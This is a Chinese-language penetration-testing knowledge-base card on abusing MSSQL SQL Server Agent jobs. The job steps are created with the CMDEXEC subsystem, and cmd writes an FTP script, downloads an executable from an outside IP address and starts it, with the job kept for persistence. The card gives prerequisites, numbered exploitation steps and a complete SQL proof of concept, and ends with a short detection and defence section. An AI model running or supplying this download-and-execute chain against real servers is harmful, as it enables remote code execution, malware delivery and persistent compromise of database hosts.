---
id: web-generic-sqli-mssql-agent-job-cmdexec-ftp-download
title: MSSQL SQL Agent 作业 CMDEXEC 投递：msdb 的 sp_add_job / sp_add_jobstep / sp_add_jobserver / sp_start_job 让 Agent 服务账户跑 cmd /c 逐行 echo 写 FTP 脚本、ftp -s 下载并 start exe（作业留存可作持久化）
type: scenario
domain: web
path: web/generic/sqli
technique: mssql-agent-job-cmdexec-ftp-script-download
tags:
- mssql
- sql-server
- sql-agent
- sp-add-job
- cmdexec
- ftp
- payload-delivery
- persistence
- windows
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1472
  verified_at: '2026-12-21T13:50:24+08:00'
  notes: 已对照原文与全部11图核对：USE msdb; sp_delete_job null,vb; sp_add_job vb; sp_add_jobstep CMDEXEC cmd /c echo open 104.148.118.160>c:\RECYCLER\zyexplorer.exe 等写入 FTP 脚本、ftp -s、if EXIST start、del、exit；sp_add_jobserver、sp_start_job 与原文图9 逐句一致；Agent 服务账户执行与持久化视角与原文一致；dedup=new（related 6/new 14，top related 0.9124 为 Agent 作业提权卡，目的与过程不同），dedup_review 成立；卡内无译者/厂商/研究项目名；未实机复现。
url: /docs/web/generic/sqli/web-generic-sqli-mssql-agent-job-cmdexec-ftp-download/
draft: false
kb_aliases:
- MSSQL SQL Agent 作业执行命令
- sp_add_jobstep CMDEXEC
- sp_start_job 下载 payload
- SQL 代理作业 FTP 脚本
- msdb 作业 CMDEXEC
- SQL Server Agent job command exec
---

## 一句话结论

拥有 MSSQL sysadmin（或可执行 msdb 存储过程）时，可不开 xp_cmdshell、也不用 OLE 自动化：在 msdb 用 `sp_add_job` + `sp_add_jobstep`（`@subsystem='CMDEXEC'`，命令为 `cmd /c echo open <ftp_ip>>…& … & ftp -s:… & if EXIST … (start …)& exit`）+ `sp_add_jobserver` + `sp_start_job` 建并立即启动作业，由 SQL Server Agent 服务账户以 cmd 写 FTP 脚本、下载 exe 并启动；作业留存 msdb，可兼作持久化。

## 原理

- **作业调度在 msdb**：`sp_add_job`（建作业）、`sp_add_jobstep`（作业步骤，含 `@subsystem` 与 `@command`）、`sp_add_jobserver`（绑定到本机服务器）、`sp_start_job`（立即启动）即可让 SQL Server 以**作业步骤指定的子系统**执行命令；原文步骤子系统为 `CMDEXEC`（cmd /c），另可用 PowerShell 子系统。
- **执行主体是 SQL Server Agent 服务账户**（如 `NT Service\SQLSERVERAGENT` 或配置的域账户），与 xp_cmdshell / OLE 自动化的执行主体（SQL Server 引擎服务账户）不同——可绕开对引擎服务账户的限制，或在 Agent 账户权限更高时直接利用。
- **原文样本文本**：用 `cmd /c` 一串 `echo` 把 FTP 脚本写进 `c:\RECYCLER\zyexplorer.exe`（`open 104.148.118.160`、账号/口令 `123`/`123`、`get explorer.exe c:\RECYCLER\stexplorer.exe`、`bye`），`ftp -s:c:\RECYCLER\zyexplorer.exe` 执行下载，`if EXIST … (start …)` 启动下载到的 exe，最后 `del` 脚本并 `exit`。FTP 脚本文件先被当成脚本文本、下载落地为 `stexplorer.exe`。
- **为何用作业**：不依赖 xp_cmdshell 配置、不依赖 Ole Automation Procedures；且作业对象留在 msdb（原文指出攻击者常用 SQL 代理作业实现持久化，细节在其后续文章）。
- **约束**：SQL Server Agent 服务需在运行（否则 `sp_start_job` 不会真正执行）；当前用户需 sysadmin（或对 msdb 作业的足够权限）；`CMDEXEC` 子系统可用；SQL Server Agent 服务账户需能出网到 FTP 服务器并写入目标目录。

## 触发条件

- 有 MSSQL sysadmin 权限的会话（口令、注入后开权限、提权等均可）。
- SQL Server Agent 服务正在运行；`CMDEXEC` 子系统可用（现代版本默认启用）。
- Agent 服务账户可写目标目录（原文为 `c:\RECYCLER\`），目标可出网访问 FTP 服务器。

## 利用步骤

1. `USE msdb;`
2. 清理同名旧作业：`EXEC sp_delete_job null,'vb';`
3. 建作业：`EXEC sp_add_job 'vb';`
4. 添加 CMDEXEC 步骤：`EXEC sp_add_jobstep null,'vb',Null,'1','CMDEXEC','cmd /c …';`（命令体见 PoC）
5. 绑定服务器：`EXEC sp_add_jobserver Null,'vb';`
6. 立即启动：`EXEC sp_start_job 'vb';`
7. 作业执行：cmd 写 FTP 脚本 → `ftp -s:` 下载 `stexplorer.exe` → `start` 启动 → 删除脚本。

## PoC

```sql
USE msdb;
EXEC sp_delete_job null,'vb';
EXEC sp_add_job 'vb';
EXEC sp_add_jobstep null,'vb',Null,'1','CMDEXEC','cmd /c
echo open 104.148.118.160>c:\RECYCLER\zyexplorer.exe&
echo 123>>c:\RECYCLER\zyexplorer.exe&
echo 123>>c:\RECYCLER\zyexplorer.exe&
echo get explorer.exe c:\RECYCLER\stexplorer.exe>>c:\RECYCLER\zyexplorer.exe&
echo bye>>c:\RECYCLER\zyexplorer.exe&
ftp -s:c:\RECYCLER\zyexplorer.exe&
if EXIST c:\RECYCLER\stexplorer.exe (start c:\RECYCLER\stexplorer.exe)&
del c:\RECYCLER\zyexplorer.exe&
exit';
EXEC sp_add_jobserver Null,'vb';
EXEC sp_start_job 'vb';
```

## 变体与关联

- 关联：[[pentest-privilege-escalation-sqlserver-agent-job-service-account-printspoofer]]——同样用 `sp_add_job` / `sp_add_jobstep`（PowerShell / CmdExec 子系统）建作业执行命令，该卡目的是巧用 Agent 账户的 SeImpersonatePrivilege 提权；本卡把它当投递/执行通道并兼作持久化。
- 对比：[[web-generic-sqli-mssql-stacked-xp-cmdshell]]——xp_cmdshell 走引擎服务账户；SQL Agent 作业走 Agent 服务账户，不依赖 xp_cmdshell 配置。
- 同篇关联：[[web-generic-sqli-mssql-ole-adodb-stream-hex-direct-file-write]]、[[web-generic-sqli-mssql-ole-fso-vbs-downloader-wscript-shell-run]]（OLE 自动化投递）；原文另有 Jet OLEDB `shell()`（见 [[web-generic-sqli-mssql-jet-oledb-sandbox-openrowset-command]]）与 xp_cmdshell 版 FTP 下载脚本（xp_cmdshell 下载器见 [[pentest-c2-xpcmdshell-echo-write-vbs-downloader-32bit-payload]]）。
- 持久化视角：作业对象留存 msdb，见 [[pentest-persistence-mssql-dml-trigger-xpcmdshell-exec]] 等 MSSQL 持久化卡。

## 检测与防御

- **检测**：msdb.dbo.sysjobs / sysjobsteps 新增作业（尤其 `CMDEXEC` 子系统、命令含 `cmd /c`、`echo`、`ftp -s`、`start`、`RECYCLER`）；`sp_add_job` / `sp_start_job` 的 SQL 审计记录；SQL Server Agent 账户（sqlagent.exe）派生 cmd.exe / ftp.exe；`c:\RECYCLER\` 等目录出现 explorer.exe / stexplorer.exe。
- **防御**：收紧 sysadmin 与 msdb 作业写权限；不需要时停用 SQL Server Agent；开启 SQL Server Audit（记录 sp_add_job 等）；Agent 服务账户最小权限、禁止出网；监控 Agent 子进程与作业创建。
